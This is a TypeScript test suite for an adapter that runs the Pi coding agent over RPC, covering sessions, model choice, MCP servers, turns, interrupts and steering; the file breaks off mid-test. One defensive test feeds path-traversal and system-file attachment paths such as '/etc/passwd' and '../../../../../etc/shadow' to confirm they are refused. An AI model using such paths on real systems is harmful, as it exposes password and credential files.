import {
  link,
  mkdir,
  mkdtemp,
  readdir,
  readFile,
  realpath,
  rm,
  stat,
  symlink,
  writeFile,
} from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { basename, dirname, join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import {
  ProviderConversationUnavailableError,
  ProviderSessionError,
  type ProviderSessionStartInput,
  type RuntimeMode,
  SteerNotSentError,
} from '../adapter';
import type { ProviderRuntimeEvent, ProviderRuntimeEventType } from '../events';
import { FAKE_PI_SESSION_ID, FakePi, type FakePiRecord } from './fake-pi';

const spawned: FakePi[] = [];
let prepare: ((pi: FakePi) => void) | undefined;

vi.mock('node:child_process', () => ({
  spawn: (_command: string, args: string[], options: { env: Record<string, string> }) => {
    const pi = new FakePi(args, options.env);
    prepare?.(pi);
    spawned.push(pi);
    return pi;
  },
}));

const { createPiAdapter, PI_COMMANDS } = await import('./pi-adapter');
const { PI_EXTENSION_SOURCE, PI_TOOL_CALL_DIALOG } = await import('./extension');
const { PI_SIGN_IN_REQUIRED } = await import('./sign-in');
const { PiRpcClient } = await import('./rpc-client');

const NATIVE = FAKE_PI_SESSION_ID;
const MODEL = { provider: 'mistral', model: 'devstral-medium-latest' };
const adapters: Array<ReturnType<typeof createPiAdapter>> = [];
let home: string;
let work: string;

beforeEach(async () => {
  spawned.length = 0;
  prepare = undefined;
  home = await mkdtemp(join(tmpdir(), 'pi-home-'));
  work = await realpath(await mkdtemp(join(tmpdir(), 'pi-work-')));
});

afterEach(async () => {
  vi.restoreAllMocks();
  await Promise.all(adapters.splice(0).map((adapter) => adapter.stopAll()));
  // Pi saves its queue, compaction and retry settings commands to the user's
  // settings.json, so none of them is ever sent.
  for (const pi of spawned)
    for (const record of pi.received)
      if (record.type !== 'extension_ui_response') expect(PI_COMMANDS).toContain(record.type);
  await rm(home, { recursive: true, force: true });
  await rm(work, { recursive: true, force: true });
});

async function flush(): Promise<void> {
  for (let i = 0; i < 5; i++) await new Promise((resolve) => setImmediate(resolve));
}

function eventsOf<T extends ProviderRuntimeEventType>(
  events: ProviderRuntimeEvent[],
  type: T
): Array<Extract<ProviderRuntimeEvent, { type: T }>> {
  return events.filter(
    (event): event is Extract<ProviderRuntimeEvent, { type: T }> => event.type === type
  );
}

async function start(input: Partial<ProviderSessionStartInput> = {}) {
  const adapter = createPiAdapter();
  adapters.push(adapter);
  const events: ProviderRuntimeEvent[] = [];
  adapter.subscribe((event) => events.push(event));
  const session = await adapter.startSession({
    sessionId: 's',
    cwd: work,
    runtimeMode: 'approval-required',
    env: { HOME: home },
    mcpServers: {},
    connectorMcpServers: [],
    ...input,
  });
  return { adapter, events, pi: spawned.at(-1)!, session };
}

async function startTurn(input: Partial<ProviderSessionStartInput> = {}) {
  const started = await start(input);
  await started.adapter.sendTurn({ sessionId: 's', turnId: 't1', text: 'go' });
  await flush();
  return started;
}

function assistant(content: unknown[], stopReason: string, input: number, errorMessage?: string) {
  return {
    role: 'assistant',
    content,
    api: 'mistral-conversations',
    provider: MODEL.provider,
    model: MODEL.model,
    usage: { input, output: 7, cacheRead: 2, cacheWrite: 0, totalTokens: input + 9 },
    stopReason,
    ...(errorMessage ? { errorMessage } : {}),
    timestamp: 1762335000000,
  };
}

/** What the Switch extension sends before `toolName` runs. */
function askAbout(
  pi: FakePi,
  dialogId: string,
  toolName: string,
  input: Record<string, unknown>,
  toolCallId = `call-${dialogId}`
): void {
  pi.emitRecord({
    type: 'extension_ui_request',
    id: dialogId,
    method: 'confirm',
    title: PI_TOOL_CALL_DIALOG,
    message: JSON.stringify({ toolCallId, toolName, input }),
  });
}

function answers(pi: FakePi): FakePiRecord[] {
  return pi.received.filter((record) => record.type === 'extension_ui_response');
}

function sessionDir(pi: FakePi): string {
  return dirname(pi.args[pi.args.indexOf('-e') + 1]!);
}

/** What Pi 1.5.0 reports when no loaded extension connects MCP servers, as it loads them. */
function unconnected(pi: FakePi, extensionPath = join(sessionDir(pi), 'switch.js')): FakePiRecord {
  return {
    type: 'extension_error',
    extensionPath,
    event: 'register_mcp_server',
    error:
      'MCP server "switch" is registered, but no loaded extension connects MCP servers; another extension may have replaced the built-in MCP support',
  };
}

const SWITCH_MCP = {
  switch: { transport: 'http' as const, url: 'http://127.0.0.1:4000/mcp' },
};

describe('starting a session', () => {
  it('runs Pi in RPC mode with the Switch extension, its MCP servers and its context, from a directory of its own', async () => {
    const { pi, session, events } = await start({
      systemContext: 'Use the Switch tools.',
      skillsDir: work,
      nativeSkillsDir: true,
      model: { id: `${MODEL.provider}/${MODEL.model}` },
      mcpServers: {
        switch: {
          transport: 'http',
          url: 'http://127.0.0.1:4000/mcp',
          headers: { Authorization: 'Bearer $token' },
        },
        echo: { transport: 'stdio', command: '/node', args: ['/echo.mjs'], env: { SAY: '!date' } },
      },
    });
    const extension = pi.args[pi.args.indexOf('-e') + 1]!;
    const dir = dirname(extension);
    expect(basename(dir)).toMatch(/^switch-pi-/);
    expect(pi.args).toEqual([
      '--mode',
      'rpc',
      '-e',
      join(dir, 'switch.js'),
      '--append-system-prompt',
      join(dir, 'context.md'),
      '--skill',
      work,
    ]);
    expect(pi.env).toEqual({ HOME: home, SWITCH_PI_SESSION: join(dir, 'session.json') });
    expect(await readFile(extension, 'utf8')).toBe(PI_EXTENSION_SOURCE);
    expect(JSON.parse(await readFile(join(dir, 'session.json'), 'utf8'))).toEqual({
      mcpServers: {
        switch: {
          url: 'http://127.0.0.1:4000/mcp',
          headers: { Authorization: 'Bearer $$token' },
          exposure: 'direct',
        },
        echo: { command: '/node', args: ['/echo.mjs'], env: { SAY: '$!date' }, exposure: 'direct' },
      },
    });
    expect(await readFile(join(dir, 'context.md'), 'utf8')).toBe('Use the Switch tools.');
    if (process.platform !== 'win32') {
      expect((await stat(dir)).mode & 0o777).toBe(0o700);
      for (const file of ['switch.js', 'session.json', 'context.md'])
        expect((await stat(join(dir, file))).mode & 0o777).toBe(0o600);
    }
    expect(pi.received.map((record) => record.type)).toEqual(['get_state', 'set_model']);
    expect(pi.commands('set_model')[0]).toMatchObject({
      provider: 'mistral',
      modelId: 'devstral-medium-latest',
    });
    expect(session.nativeSessionId).toBe(NATIVE);
    expect(events.map((event) => event.type)).toEqual([
      'session.state.changed',
      'session.started',
      'session.state.changed',
    ]);
    // Nothing of Pi's own configuration is written.
    expect(await readdir(home)).toEqual([]);
  });

  it('removes its directory once the session stops', async () => {
    const { adapter, events, pi } = await start();
    const dir = dirname(pi.args[pi.args.indexOf('-e') + 1]!);
    await adapter.stopSession('s');
    await expect(stat(dir)).rejects.toMatchObject({ code: 'ENOENT' });
    expect(eventsOf(events, 'session.exited')).toMatchObject([{ reason: 'Session stopped' }]);
    expect(adapter.hasSession('s')).toBe(false);
  });

  it('resumes a conversation Pi has saved for the directory', async () => {
    prepare = (pi) =>
      pi.answer('get_state', () => ({
        data: {
          model: { id: MODEL.model, provider: MODEL.provider },
          sessionId: NATIVE,
          messageCount: 4,
        },
      }));
    const { pi, session } = await start({ resume: { nativeSessionId: NATIVE } });
    expect(pi.args.slice(0, 4)).toEqual(['--mode', 'rpc', '--session-id', NATIVE]);
    expect(session.nativeSessionId).toBe(NATIVE);
  });

  it('asks for a fresh conversation when Pi has none to resume, leaving nothing behind', async () => {
    await expect(start({ resume: { nativeSessionId: NATIVE } })).rejects.toBeInstanceOf(
      ProviderConversationUnavailableError
    );
    const dir = dirname(spawned[0]!.args[spawned[0]!.args.indexOf('-e') + 1]!);
    await expect(stat(dir)).rejects.toMatchObject({ code: 'ENOENT' });
  });

  it('says how to sign in when Pi has no model it can use', async () => {
    // What Pi 1.5.0 answers with no credential: a placeholder model, on which
    // every prompt is refused with "No API key found for the selected model."
    prepare = (pi) =>
      pi.answer('get_state', () => ({
        data: {
          model: { id: 'unknown', name: 'unknown', api: 'unknown', provider: 'unknown' },
          sessionId: NATIVE,
          messageCount: 0,
        },
      }));
    await expect(start()).rejects.toThrow(PI_SIGN_IN_REQUIRED);
    expect(spawned[0]!.received.map((record) => record.type)).toEqual(['get_state']);
  });

  it('says what stopped Pi when it exits as it starts', async () => {
    prepare = (pi) => {
      pi.answer('get_state', () => null);
      pi.stderr.write('Failed to load extension "/tmp/x/switch.js": boom\n');
      pi.exit(1, null);
    };
    await expect(start()).rejects.toThrow(
      /Could not start Pi: .*code 1.*\n.*Failed to load extension/s
    );
  });

  it("passes on Pi's refusal of the chosen model", async () => {
    prepare = (pi) =>
      pi.answer('set_model', (command) => ({
        error: `Model not found: ${String(command.provider)}/${String(command.modelId)}`,
      }));
    await expect(start({ model: { id: 'mistral/no-such-model' } })).rejects.toThrow(
      'Model not found: mistral/no-such-model'
    );
  });

  it('takes a model named without its provider as the given login’s, as the forms take one', async () => {
    const env = {
      HOME: home,
      SWITCH_PI_LOGIN_MODEL: 'amazon-bedrock/eu.anthropic.claude-sonnet-5',
      SWITCH_PI_LOGIN_PROVIDER: 'amazon-bedrock',
    };
    const { adapter, pi } = await start({ env, model: { id: 'eu.anthropic.claude-opus-5' } });
    expect(pi.commands('set_model')[0]).toMatchObject({
      provider: 'amazon-bedrock',
      modelId: 'eu.anthropic.claude-opus-5',
    });
    // A model that names its provider is used as it is.
    await adapter.setModel('s', { id: 'amazon-bedrock/eu.anthropic.claude-sonnet-5' });
    expect(pi.commands('set_model').at(-1)).toMatchObject({
      provider: 'amazon-bedrock',
      modelId: 'eu.anthropic.claude-sonnet-5',
    });
    // And so on each turn that names one.
    await adapter.sendTurn({
      sessionId: 's',
      turnId: 't1',
      text: 'go',
      model: { id: 'eu.anthropic.claude-haiku-4-5-20251001-v1:0' },
    });
    await flush();
    expect(pi.commands('set_model').at(-1)).toMatchObject({
      provider: 'amazon-bedrock',
      modelId: 'eu.anthropic.claude-haiku-4-5-20251001-v1:0',
    });
  });

  it('starts on the model of an OpenAI-compatible endpoint a login names', async () => {
    const { pi } = await start({
      env: {
        HOME: home,
        SWITCH_PI_OPENAI_BASE_URL: 'https://llm.example.test/v1',
        SWITCH_PI_OPENAI_COMPATIBLE_MODEL: 'qwen3-coder',
        SWITCH_PI_LOGIN_MODEL: 'openai/qwen3-coder',
        SWITCH_PI_LOGIN_PROVIDER: 'openai',
      },
    });
    // The extension reads these from Pi's environment and registers the model.
    expect(pi.env).toMatchObject({
      SWITCH_PI_OPENAI_BASE_URL: 'https://llm.example.test/v1',
      SWITCH_PI_OPENAI_COMPATIBLE_MODEL: 'qwen3-coder',
    });
    expect(pi.commands('set_model')).toEqual([
      expect.objectContaining({ provider: 'openai', modelId: 'qwen3-coder' }),
    ]);
  });

  it('still refuses a model without its provider where no login names one', async () => {
    await expect(start({ model: { id: 'eu.anthropic.claude-opus-5' } })).rejects.toThrow(
      'Pi names models provider/model; eu.anthropic.claude-opus-5 is not one.'
    );
  });

  it('on a given login, runs Pi on an agent directory without the person’s auth.json, keeping the rest', async () => {
    const own = join(home, '.pi', 'agent');
    await mkdir(join(own, 'extensions'), { recursive: true });
    await writeFile(join(own, 'auth.json'), JSON.stringify({ anthropic: { type: 'oauth' } }));
    await writeFile(join(own, 'settings.json'), '{"theme":"dark"}');
    await writeFile(join(own, 'models.json'), '{"providers":{}}');
    const { adapter, pi } = await start({
      env: { HOME: home, SWITCH_PI_LOGIN_MODEL: '', SWITCH_PI_LOGIN_PROVIDER: 'openai' },
    });
    const agentDir = pi.env.PI_CODING_AGENT_DIR!;
    expect(agentDir).toBe(join(sessionDir(pi), 'agent'));
    expect((await readdir(agentDir)).sort()).toEqual([
      'extensions',
      'models.json',
      'sessions',
      'settings.json',
    ]);
    expect(await readFile(join(agentDir, 'settings.json'), 'utf8')).toBe('{"theme":"dark"}');
    // Conversations are saved in the person's own sessions folder, so a session resumes.
    expect(await realpath(join(agentDir, 'sessions'))).toBe(await realpath(join(own, 'sessions')));
    await adapter.stopSession('s');
    expect((await readdir(own)).sort()).toEqual([
      'auth.json',
      'extensions',
      'models.json',
      'sessions',
      'settings.json',
    ]);
  });

  it('takes the person’s agent directory from PI_CODING_AGENT_DIR, and leaves it alone without a login', async () => {
    const own = join(home, 'pi-profile');
    await mkdir(own, { recursive: true });
    await writeFile(join(own, 'auth.json'), '{}');
    await writeFile(join(own, 'settings.json'), '{}');
    const given = await start({
      env: { HOME: home, PI_CODING_AGENT_DIR: '~/pi-profile', SWITCH_PI_LOGIN_PROVIDER: 'openai' },
    });
    expect((await readdir(given.pi.env.PI_CODING_AGENT_DIR!)).sort()).toEqual([
      'sessions',
      'settings.json',
    ]);
    await given.adapter.stopSession('s');
    const own2 = await start({ env: { HOME: home, PI_CODING_AGENT_DIR: '~/pi-profile' } });
    expect(own2.pi.env.PI_CODING_AGENT_DIR).toBe('~/pi-profile');
  });

  it("refuses an MCP server that the user's Pi configuration would take for the session's", async () => {
    const agentDir = join(home, '.pi', 'agent');
    await mkdir(agentDir, { recursive: true });
    await writeFile(
      join(agentDir, 'mcp.json'),
      JSON.stringify({ mcpServers: { switch: { command: 'my-switch' } } })
    );
    await expect(
      start({ mcpServers: { switch: { transport: 'http', url: 'http://127.0.0.1:4000/mcp' } } })
    ).rejects.toThrow(join(agentDir, 'mcp.json'));
    expect(spawned).toEqual([]);
  });

  it("refuses to start when nothing in Pi connects the session's MCP servers, leaving nothing behind", async () => {
    // Pi writes this as it loads its extensions, before it reads get_state:
    // its built-in MCP support is turned off ("-builtin:mcp") or replaced.
    prepare = (pi) => pi.emitRecord(unconnected(pi));
    await expect(start({ mcpServers: SWITCH_MCP })).rejects.toThrow(
      /\] Pi cannot connect the session's MCP servers, so the agent would have no Switch tools \(MCP server "switch" is registered, but no loaded extension connects MCP servers.*remove "-builtin:mcp"/
    );
    await expect(stat(sessionDir(spawned[0]!))).rejects.toMatchObject({ code: 'ENOENT' });
  });

  it('stops a running session the same way, and only for its own servers', async () => {
    const { adapter, events, pi } = await startTurn({ mcpServers: SWITCH_MCP });
    pi.emitRecord(unconnected(pi, '/home/me/.pi/agent/extensions/other.ts'));
    await flush();
    expect(adapter.hasSession('s')).toBe(true);
    expect(eventsOf(events, 'runtime.warning')).toMatchObject([
      { message: expect.stringMatching(/^A Pi extension failed in register_mcp_server: /) },
    ]);
    pi.emitRecord(unconnected(pi));
    await vi.waitFor(() => expect(eventsOf(events, 'session.exited')).toHaveLength(1));
    const [error] = eventsOf(events, 'runtime.error');
    expect(error!.message).toMatch(/^Pi cannot connect the session's MCP servers/);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { outcome: 'error', message: error!.message },
    ]);
    expect(eventsOf(events, 'session.exited')).toMatchObject([{ reason: error!.message }]);
    await vi.waitFor(() => expect(stat(sessionDir(pi))).rejects.toMatchObject({ code: 'ENOENT' }));
  });

  it('removes its directory even when Pi does not stop, and says so', async () => {
    const { adapter, events, pi } = await start();
    vi.spyOn(PiRpcClient.prototype, 'dispose').mockRejectedValueOnce(
      new Error('Pi did not exit after termination.')
    );
    await expect(adapter.stopSession('s')).rejects.toThrow('Pi did not exit after termination.');
    await expect(stat(sessionDir(pi))).rejects.toMatchObject({ code: 'ENOENT' });
    expect(eventsOf(events, 'session.exited')).toHaveLength(1);
    expect(adapter.hasSession('s')).toBe(false);
  });
});

describe('a turn', () => {
  it('streams the reply and ends when Pi settles, not when one of its runs ends', async () => {
    const { events, pi } = await startTurn();
    expect(pi.commands('prompt')).toMatchObject([{ message: 'go' }]);
    for (const record of [
      { type: 'agent_start' },
      { type: 'turn_start' },
      { type: 'message_end', message: assistant([], 'error', 120, '429 Too Many Requests') },
      { type: 'agent_end', messages: [], willRetry: true },
      {
        type: 'auto_retry_start',
        attempt: 1,
        maxAttempts: 3,
        delayMs: 2000,
        errorMessage: '429 Too Many Requests',
      },
      { type: 'message_start', message: assistant([], 'pending', 0) },
      {
        type: 'message_update',
        assistantMessageEvent: { type: 'thinking_delta', delta: 'Greet.' },
      },
      { type: 'message_update', assistantMessageEvent: { type: 'text_delta', delta: 'Hel' } },
      { type: 'message_update', assistantMessageEvent: { type: 'text_delta', delta: 'lo' } },
      {
        type: 'message_end',
        message: assistant(
          [
            { type: 'thinking', thinking: 'Greet.' },
            { type: 'text', text: 'Hello' },
          ],
          'stop',
          130
        ),
      },
      { type: 'agent_end', messages: [], willRetry: false },
    ])
      pi.emitRecord(record);
    await flush();
    expect(eventsOf(events, 'turn.completed')).toEqual([]);
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    expect(eventsOf(events, 'runtime.warning')).toMatchObject([
      { message: 'Pi is retrying a failed model call (attempt 1 of 3): 429 Too Many Requests' },
    ]);
    expect(
      eventsOf(events, 'content.delta')
        .map((event) => event.delta)
        .join('')
    ).toBe('Hello');
    expect(
      eventsOf(events, 'item.completed').map(({ item }) => [item.type, item.status, item.text])
    ).toEqual([
      ['reasoning', 'completed', 'Greet.'],
      ['assistant_message', 'completed', 'Hello'],
    ]);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      {
        turnId: 't1',
        outcome: 'completed',
        usage: [
          {
            model: 'mistral/devstral-medium-latest',
            inputTokens: 250,
            outputTokens: 14,
            cacheReadTokens: 4,
            cacheWriteTokens: 0,
          },
        ],
      },
    ]);
  });

  it('ends with an error when its last model call failed', async () => {
    const { events, pi } = await startTurn();
    pi.emitRecord({ type: 'message_end', message: assistant([], 'error', 10, 'Invalid API key') });
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { outcome: 'error', message: 'Invalid API key' },
    ]);
  });

  it('ends with an error when Pi refuses the prompt', async () => {
    prepare = (pi) => pi.answer('prompt', () => ({ error: 'Agent is already processing.' }));
    const { events } = await startTurn();
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { outcome: 'error', message: 'Agent is already processing.' },
    ]);
  });

  it('sends images inline and names other attachments by path', async () => {
    const { adapter, pi } = await start();
    const image = join(work, 'shot.png');
    const pdf = join(work, 'notes.pdf');
    await writeFile(image, Buffer.from([137, 80, 78, 71]));
    await adapter.sendTurn({
      sessionId: 's',
      turnId: 't1',
      text: 'Look',
      attachments: [
        { path: image, mimeType: 'image/png' },
        { path: pdf, mimeType: 'application/pdf' },
      ],
    });
    await vi.waitFor(() => expect(pi.commands('prompt')).toHaveLength(1));
    expect(pi.commands('prompt')).toMatchObject([
      {
        message: `Look\n\nAttached files:\n- ${pdf}`,
        images: [{ type: 'image', data: 'iVBORw==', mimeType: 'image/png' }],
      },
    ]);
  });

  it('refuses attachments with paths outside the workspace or path traversal', async () => {
    const { adapter } = await start();
    for (const attachment of [
      { path: '/etc/passwd', mimeType: 'image/png' },
      { path: '../../../../../etc/shadow', mimeType: 'text/plain' },
      { path: join(work, '..', 'outside.txt'), mimeType: 'text/plain' },
      { path: 'invalid\0path.txt', mimeType: 'text/plain' },
    ]) {
      await expect(
        adapter.sendTurn({
          sessionId: 's',
          turnId: 't1',
          text: 'Look',
          attachments: [attachment],
        })
      ).rejects.toBeInstanceOf(ProviderSessionError);
    }
  });

  it('refuses attachments whose symlink target resolves outside the workspace or to nothing', async () => {
    const { adapter } = await start();
    const outside = join(home, 'secret.png');
    await writeFile(outside, 'secret');
    const symlinkOutside = join(work, 'symlink.png');
    const symlinkDangling = join(work, 'dangling.txt');
    await symlink(outside, symlinkOutside);
    await symlink(join(work, '..', 'not-there.txt'), symlinkDangling);

    await expect(
      adapter.sendTurn({
        sessionId: 's',
        turnId: 't1',
        text: 'Look',
        attachments: [{ path: symlinkOutside, mimeType: 'image/png' }],
      })
    ).rejects.toBeInstanceOf(ProviderSessionError);

    await expect(
      adapter.sendTurn({
        sessionId: 's',
        turnId: 't1',
        text: 'Look',
        attachments: [{ path: symlinkDangling, mimeType: 'text/plain' }],
      })
    ).rejects.toBeInstanceOf(ProviderSessionError);
  });

  it('accepts a file the host staged outside the workspace, and nothing else there', async () => {
    const staged = join(home, 'session', 'attachments');
    await mkdir(join(staged, 'abc'), { recursive: true });
    await writeFile(join(staged, 'abc', 'plot.txt'), 'staged');
    await writeFile(join(home, 'session', 'config.json'), '{}');

    const { adapter, pi } = await start({ attachmentRoot: staged });
    await adapter.sendTurn({
      sessionId: 's',
      turnId: 't1',
      text: 'Look',
      attachments: [{ path: join(staged, 'abc', 'plot.txt'), mimeType: 'text/plain' }],
    });
    await vi.waitFor(() => expect(pi.commands('prompt')).toHaveLength(1));
    expect(pi.commands('prompt')).toMatchObject([
      {
        message: `Look\n\nAttached files:\n- ${join(await realpath(staged), 'abc', 'plot.txt')}`,
      },
    ]);

    await expect(
      adapter.sendTurn({
        sessionId: 's',
        turnId: 't2',
        text: 'Look',
        attachments: [{ path: join(home, 'session', 'config.json'), mimeType: 'text/plain' }],
      })
    ).rejects.toBeInstanceOf(ProviderSessionError);
  });

  it('holds a message sent mid-turn until the turn settles', async () => {
    const { adapter, events, pi } = await startTurn();
    expect(await adapter.sendTurn({ sessionId: 's', turnId: 't2', text: 'next' })).toEqual({
      turnId: 't2',
    });
    await flush();
    expect(pi.commands('prompt')).toHaveLength(1);
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    expect(pi.commands('prompt').map((command) => command.message)).toEqual(['go', 'next']);
    expect(eventsOf(events, 'turn.started').map((event) => event.turnId)).toEqual(['t1', 't2']);
  });

  it('answers what is still asked before it aborts, and ends interrupted', async () => {
    const { adapter, events, pi } = await startTurn();
    pi.emitRecord({
      type: 'message_update',
      assistantMessageEvent: { type: 'text_delta', delta: '1\n2\n' },
    });
    askAbout(pi, 'd1', 'bash', { command: 'sleep 100' });
    await flush();
    pi.answer('abort', () => {
      pi.emitRecord({ type: 'agent_settled', aborted: true });
      return {};
    });
    await adapter.interruptTurn('s');
    await flush();
    expect(pi.received.slice(-2)).toMatchObject([
      { type: 'extension_ui_response', id: 'd1', cancelled: true },
      { type: 'abort' },
    ]);
    expect(eventsOf(events, 'request.resolved')).toMatchObject([{ decision: 'cancel' }]);
    expect(eventsOf(events, 'item.completed')).toMatchObject([
      { item: { type: 'assistant_message', status: 'failed', text: '1\n2\n' } },
    ]);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([{ outcome: 'interrupted' }]);
  });

  it('ends interrupted once Pi is idle, even when no run was left to settle', async () => {
    const { adapter, events } = await startTurn();
    await adapter.interruptTurn('s');
    expect(eventsOf(events, 'turn.completed')).toMatchObject([{ outcome: 'interrupted' }]);
  });

  it('ends with an error when Pi exits mid-turn, with what was asked and queued, and refuses what follows', async () => {
    const { adapter, events, pi } = await startTurn();
    askAbout(pi, 'd1', 'bash', { command: 'make' });
    await adapter.sendTurn({ sessionId: 's', turnId: 't2', text: 'next' });
    await flush();
    const [request] = eventsOf(events, 'request.opened');
    pi.stderr.write('FATAL ERROR: JavaScript heap out of memory\n');
    pi.exit(1, null);
    await vi.waitFor(() => expect(eventsOf(events, 'session.exited')).toHaveLength(1));
    const reason = eventsOf(events, 'session.exited')[0]!.reason;
    expect(reason).toMatch(
      /^Pi exited \(code 1, signal null\): FATAL ERROR: JavaScript heap out of memory$/
    );
    expect(eventsOf(events, 'request.resolved')).toMatchObject([
      { requestId: request!.requestId, decision: 'cancel' },
    ]);
    expect(eventsOf(events, 'turn.started').map((event) => event.turnId)).toEqual(['t1']);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { turnId: 't1', outcome: 'error', message: reason },
      { turnId: 't2', outcome: 'error', message: reason },
    ]);
    expect(pi.commands('prompt')).toHaveLength(1);
    await vi.waitFor(() => expect(stat(sessionDir(pi))).rejects.toMatchObject({ code: 'ENOENT' }));
    await expect(
      adapter.sendTurn({ sessionId: 's', turnId: 't3', text: 'hi' })
    ).rejects.toBeInstanceOf(ProviderSessionError);
  });

  it('ends interrupted when Pi aborts the run itself', async () => {
    const { events, pi } = await startTurn();
    pi.emitRecord({ type: 'agent_settled', aborted: true });
    await flush();
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { turnId: 't1', outcome: 'interrupted', message: 'Interrupted.' },
    ]);
  });

  it('ends a turn whose prompt an extension handled itself, as no run follows it', async () => {
    prepare = (pi) => pi.answer('prompt', () => ({ data: { disposition: 'handled' } }));
    const { events } = await startTurn();
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { turnId: 't1', outcome: 'completed' },
    ]);
  });

  it('refuses a tool call asked about while the turn is being interrupted, even with full access', async () => {
    const { adapter, events, pi } = await startTurn({ runtimeMode: 'full-access' });
    pi.answer('abort', () => null);
    const interrupting = adapter.interruptTurn('s');
    askAbout(pi, 'd1', 'read', { path: 'README.md' });
    await flush();
    expect(answers(pi)).toEqual([{ type: 'extension_ui_response', id: 'd1', confirmed: false }]);
    pi.emitRecord({
      type: 'response',
      id: pi.commands('abort')[0]!.id,
      command: 'abort',
      success: true,
    });
    await interrupting;
    expect(eventsOf(events, 'turn.completed')).toMatchObject([{ outcome: 'interrupted' }]);
  });

  it('answers what is still asked before it stops Pi', async () => {
    const { adapter, events, pi } = await startTurn();
    askAbout(pi, 'd1', 'bash', { command: 'make' });
    await flush();
    await adapter.stopSession('s');
    expect(pi.received.at(-1)).toEqual({
      type: 'extension_ui_response',
      id: 'd1',
      cancelled: true,
    });
    expect(eventsOf(events, 'request.resolved')).toMatchObject([{ decision: 'cancel' }]);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { outcome: 'interrupted', message: 'Session stopped' },
    ]);
  });
});

describe('a message sent while a turn runs', () => {
  const steer = (adapter: ReturnType<typeof createPiAdapter>, text = 'also say hello to john') =>
    adapter.sendTurn({ sessionId: 's', turnId: 't2', expectedTurnId: 't1', text });

  it('joins the running turn through Pi’s steering queue, which ends once', async () => {
    const { adapter, events, pi } = await startTurn();
    expect(adapter.capabilities.steering).toBe(true);
    expect(await steer(adapter)).toEqual({ turnId: 't2', steeredInto: 't1' });
    expect(pi.commands('steer')).toMatchObject([{ message: 'also say hello to john' }]);
    pi.readSteered();
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    expect(eventsOf(events, 'turn.started').map((event) => event.turnId)).toEqual(['t1']);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { turnId: 't1', outcome: 'completed' },
    ]);
    expect(pi.commands('prompt')).toHaveLength(1);
    expect(pi.commands('clear_queue')).toEqual([]);
  });

  it('is not sent into another turn, or when none runs', async () => {
    const { adapter, pi } = await start();
    await expect(steer(adapter)).rejects.toBeInstanceOf(SteerNotSentError);
    await adapter.sendTurn({ sessionId: 's', turnId: 't1', text: 'go' });
    await flush();
    await expect(
      adapter.sendTurn({ sessionId: 's', turnId: 't2', expectedTurnId: 't0', text: 'late' })
    ).rejects.toBeInstanceOf(SteerNotSentError);
    expect(pi.commands('steer')).toEqual([]);
  });

  it('is not sent when Pi refuses it, so the host queues it', async () => {
    prepare = (pi) =>
      pi.answer('steer', () => ({ error: 'Extension commands are not allowed with steer' }));
    const { adapter } = await startTurn();
    await expect(steer(adapter)).rejects.toThrow(
      new SteerNotSentError(
        'Pi did not take the message: Extension commands are not allowed with steer'
      )
    );
  });

  it('runs in the same turn when Pi settles before reading it', async () => {
    const { adapter, events, pi } = await startTurn();
    await steer(adapter);
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    expect(pi.commands('clear_queue')).toHaveLength(1);
    expect(pi.commands('prompt').map((record) => record.message)).toEqual([
      'go',
      'also say hello to john',
    ]);
    expect(eventsOf(events, 'turn.completed')).toEqual([]);
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { turnId: 't1', outcome: 'completed' },
    ]);
  });

  it('is dropped from Pi’s queue when the turn is interrupted, so the next turn never reads it', async () => {
    const { adapter, events, pi } = await startTurn();
    await steer(adapter);
    await adapter.interruptTurn('s');
    await flush();
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { outcome: 'interrupted', unreadSteered: 1 },
    ]);
    expect(pi.commands('clear_queue')).toHaveLength(1);
    expect(pi.steering).toEqual([]);
    expect(pi.commands('prompt')).toHaveLength(1);
  });

  it('says how many went unread when Pi settles aborted before reading them', async () => {
    const { adapter, events, pi } = await startTurn();
    await steer(adapter);
    await steer(adapter, 'and to ada');
    pi.emitRecord({ type: 'agent_settled', aborted: true });
    await flush();
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { turnId: 't1', outcome: 'interrupted', unreadSteered: 2 },
    ]);
    expect(pi.commands('prompt')).toHaveLength(1);
  });

  it('claims none unread once Pi read what was steered', async () => {
    const { adapter, events, pi } = await startTurn();
    await steer(adapter);
    pi.readSteered();
    pi.emitRecord({ type: 'agent_settled', aborted: true });
    await flush();
    const [completed] = eventsOf(events, 'turn.completed');
    expect(completed).toMatchObject({ outcome: 'interrupted' });
    expect(completed).not.toHaveProperty('unreadSteered');
  });

  it('keeps a late-read message’s images when Pi rewrote its text', async () => {
    const { adapter, pi } = await startTurn();
    const image = join(work, 'shot.png');
    await writeFile(image, Buffer.from([137, 80, 78, 71]));
    // Pi expands a skill command into its own words in the queue.
    pi.answer('steer', () => {
      pi.steering.push('Expanded skill instructions');
      return { data: { disposition: 'queued' } };
    });
    await adapter.sendTurn({
      sessionId: 's',
      turnId: 't2',
      expectedTurnId: 't1',
      text: '/skill:review',
      attachments: [{ path: image, mimeType: 'image/png' }],
    });
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    expect(pi.commands('prompt').at(-1)).toMatchObject({
      message: 'Expanded skill instructions',
      images: [{ type: 'image', data: 'iVBORw==', mimeType: 'image/png' }],
    });
  });

  it('is taken back and refused when Pi settled as it arrived', async () => {
    const { adapter, events, pi } = await startTurn();
    pi.answer('steer', (command) => {
      pi.emitRecord({ type: 'agent_settled', aborted: false });
